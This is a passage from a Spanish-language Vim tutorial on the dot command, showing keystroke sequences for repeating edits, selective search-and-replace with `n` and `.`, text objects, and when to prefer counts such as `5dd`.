Imagina un fichero donde aparece "target" varias veces y solo quieres sustituirlo por "host" en algunas:

```bash
# Fichero con "target" que quiero cambiar a "host" en ciertos sitios (no todos):

/target       → buscar "target"
ciw           → cambiar la palabra
host          → escribir el reemplazo
Esc           → salir de Insert

n             → saltar a la siguiente aparición
.             → aplicar el mismo cambio (ciw + "host" + Esc)
n             → siguiente
.             → aplicar
n             → siguiente (esta no quiero cambiarla)
n             → siguiente
.             → aplicar
```

Copiar

La combinación `n` + `.` es un buscar y reemplazar hecho a mano. En cada coincidencia ves el contexto y decides si aplicas el cambio o pasas a la siguiente. Es una alternativa muy cómoda a `:%s/target/host/gc`.

### Añadir algo al final de varias líneas

```cpp
# Añadir ";" al final de varias líneas:
A;Esc         → ir al final de la línea, escribir ";", salir
j             → bajar
.             → repetir (A + ";" + Esc)
j.            → bajar y repetir
j.            → otra vez
```

Copiar

### Borrar varias palabras seguidas

```undefined
daw           → borrar una palabra con su espacio
.             → borrar la siguiente
.             → otra más
```

Copiar

### Indentar líneas sueltas

```ruby
>>            → indentar la línea actual
j             → bajar
.             → indentar esa también
j.            → bajar e indentar
```

Copiar

## Pensar las ediciones para el punto

Usar el punto es fácil. Lo que de verdad marca la diferencia es **plantear cada edición de forma que el punto te sirva después**, lo que implica escoger bien el operador para que al repetirlo haga justo lo que buscas.

### Borrar la primera palabra de varias líneas

```perl
# Opción 1 — no aprovecha el dot:
0dw           → ir al inicio, borrar palabra
j0dw          → bajar, ir al inicio, borrar palabra
j0dw          → otra vez

# Opción 2 — diseñada para el dot:
0dw           → ir al inicio, borrar palabra
j0.           → bajar, inicio, dot repite dw
j0.           → otra vez (pero necesito 0 cada vez)

# Opción 3 — con líneas indentadas, usando ^:
^dw           → primer carácter no-blanco, borrar palabra
j^.           → bajar, primer carácter no-blanco, dot repite dw
j^.           → otra vez (el ^ lo pones tú, el dot no lo repite)
```

Copiar

Ten en cuenta que el punto **solo repite el cambio y nunca el movimiento** que hiciste antes. Llevar el cursor al sitio te toca a ti. Del cambio ya se encarga el punto.

### Cambiar un valor en varias líneas

```makefile
# Fichero de configuración:
timeout=30
retries=30
delay=30

# Quiero cambiar todos los "30" por "60":
/30           → buscar "30"
ciw           → cambiar la palabra
60            → escribir "60"
Esc           → salir de Insert

n.            → siguiente aparición + aplicar cambio
n.            → otra vez
```

Copiar

## El punto con text objects

Con text objects el punto gana todavía más, porque la acción no exige que el cursor esté en una posición exacta:

```bash
ci"           → cambiar contenido entre comillas
nueva_ip      → escribir el reemplazo
Esc           → salir

# Mover a otra línea que también tiene comillas:
j             → bajar (o navegar como sea)
.             → repite ci" + "nueva_ip" + Esc
              → cambia el contenido entre las comillas de ESTA línea
```

Copiar

`ci"` localiza las comillas de la línea por sí solo, así que el punto hace bien su trabajo aunque el cursor no esté justo encima de ellas.

## Punto o número

Para borrar 5 líneas tienes dos caminos:

```bash
5dd           → borrar 5 líneas de una vez
dd....        → borrar una línea, repetir 4 veces con dot
```

Copiar

Si sabes que son exactamente 5, `5dd` es más rápido. Si no lo tienes claro, `dd` seguido de puntos te deja ir borrando y parar cuando quieras. Además, si te pasas, cada `u` solo recupera una línea en vez de las 5 de golpe.

## Puntos clave

- `.` repite el último cambio, entendiendo como cambio cualquier acción que modifique el buffer.
- Lo que escribes en una misma entrada a Insert cuenta como un solo cambio.
- Combinar `n` con `.` te da un buscar y reemplazar selectivo en el que decides coincidencia a coincidencia.
- El punto **no repite movimientos**. Colocar el cursor es cosa tuya.
- Plantea cada edición pensando en repetirla, eligiendo el operador y el text object adecuados.
- Con text objects como `ciw`, `ci"` o `ci{` el punto rinde más porque no depende de la posición exacta del cursor.
- `dd....` da más control y un deshacer más fino. `5dd` es más rápido cuando sabes cuántas líneas son.
